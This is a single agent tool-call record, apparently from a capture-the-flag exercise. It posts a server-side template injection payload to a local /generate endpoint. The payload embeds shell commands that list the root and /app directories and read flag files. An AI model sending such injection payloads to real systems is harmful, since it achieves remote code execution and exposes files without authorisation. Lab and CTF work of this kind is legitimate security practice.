# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"number":"1","sentence":"\u003c%= `ls -la / ; ls -la /app 2\u003e/dev/null ; cat /flag* /app/flag* 2\u003e/dev/null` %\u003e"},"method":"POST","save-packet":true,"url":"http://127.0.0.1:4567/generate"},"identifier":"ssti_rce_read_flag"}
```

